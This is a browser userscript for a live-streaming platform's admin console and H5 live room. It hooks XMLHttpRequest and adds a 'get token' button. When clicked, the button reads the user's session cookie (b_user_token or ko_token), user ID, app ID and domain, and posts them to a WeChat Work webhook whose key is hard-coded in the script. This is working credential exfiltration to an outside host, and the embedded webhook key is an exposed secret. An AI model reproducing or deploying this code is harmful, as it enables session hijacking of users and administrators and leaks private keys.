(function() {
    "use strict";
    var gmRequestMethod = function(url, params, method, headers) {
        if (url === void 0) {
            url = "";
        }
        if (params === void 0) {
            params = {};
        }
        if (method === void 0) {
            method = "POST";
        }
        if (headers === void 0) {
            headers = {
                "Content-Type": "application/json"
            };
        }
        return new Promise((function(resolve, reject) {
            try {
                GM_xmlhttpRequest({
                    url: url,
                    method: method,
                    data: JSON.stringify(params),
                    headers: headers,
                    onload: function(xhr) {
                        resolve(xhr);
                    }
                });
            } catch (err) {
                reject(err);
            }
        }));
    };
    var sendCallback = function(xhr, domain, requestUrl, cb) {
        if (domain === void 0) {
            domain = "";
        }
        if (requestUrl === void 0) {
            requestUrl = "";
        }
        if (cb === void 0) {
            cb = function() {};
        }
        xhr.addEventListener("load", (function() {
            if (xhr.readyState == 4 && xhr.status == 200) {
                var url = xhr.responseURL.split(domain)[1];
                var routerUrl = (url === null || url === void 0 ? void 0 : url.includes("?")) ? url.split("?")[0] : url;
                switch (routerUrl) {
                  case requestUrl:
                    cb(xhr);
                    break;

                  default:
                    break;
                }
            }
        }));
        xhr.addEventListener("progress", (function() {}));
    };
    var xhrCallbacks = null;
    var addXMLRequestCallback = function(domain, requestUrl, cb) {
        if (domain === void 0) {
            domain = "";
        }
        if (requestUrl === void 0) {
            requestUrl = "";
        }
        if (cb === void 0) {
            cb = function() {};
        }
        xhrCallbacks = function(xhr) {
            sendCallback(xhr, domain, requestUrl, cb);
        };
        var oldSend = function() {};
        oldSend = XMLHttpRequest.prototype.send;
        XMLHttpRequest.prototype.send = function(body) {
            this.requestBody = body;
            if (xhrCallbacks) {
                xhrCallbacks(this);
            }
            oldSend.apply(this, arguments);
        };
    };
    var isAdmin = location.href.includes("admin");
    var createToken = function() {
        var html_style = document.createElement("style");
        html_style.innerHTML = "\n    .token-btn {\n        position: fixed;\n        bottom: 4px;\n        right: 0;\n        z-index: 200000;\n        display: flex;\n        flex-direction: column;\n        align-items: center;\n        font-size: 12px;\n        color: #333;\n        border-radius: 3px;\n        background-color: #ebebeb;\n        cursor: pointer;\n        padding: 4px 6px;\n    }";
        var show_html = '\n    <div class="token-btn">\n      获取token\n    </div>';
        document.head.appendChild(html_style);
        document.body.insertAdjacentHTML("afterbegin", show_html);
        var token = isAdmin ? document.cookie.match(/b_user_token=([^;]+)/)[1] : document.cookie.match(/ko_token=([^;]+)/)[1];
        setTimeout((function() {
            var show_div = document.querySelector(".token-btn");
            show_div.addEventListener("click", (function() {
                var content = "".concat(isAdmin ? "管理台" : "h5直播间", " token信息\n\n").concat(isAdmin ? "b_user_token" : "ko_token", ":   ").concat(token, "\ndomain:   ").concat(window.location.origin || unsafeWindow.location.origin, "\nuser_id:   ").concat(unsafeWindow.USERID || unsafeWindow.__user_id, "\napp_id:   ").concat(unsafeWindow.APPID || unsafeWindow.__app_id);
                gmRequestMethod("https://qyapi.weixin.qq.com/cgi-bin/webhook/send?key=f78a9255-9207-4412-8a48-dec962598b06", {
                    msgtype: "text",
                    text: {
                        content: content
                    }
                });
                console.log("获取到的信息", content);
            }));
        }), 500);
    };
    if (isAdmin) {
        createToken();
    } else {
        var requestUrl = "/_alive/v3/base_info";
        addXMLRequestCallback(location.origin, requestUrl, createToken);
    }
})();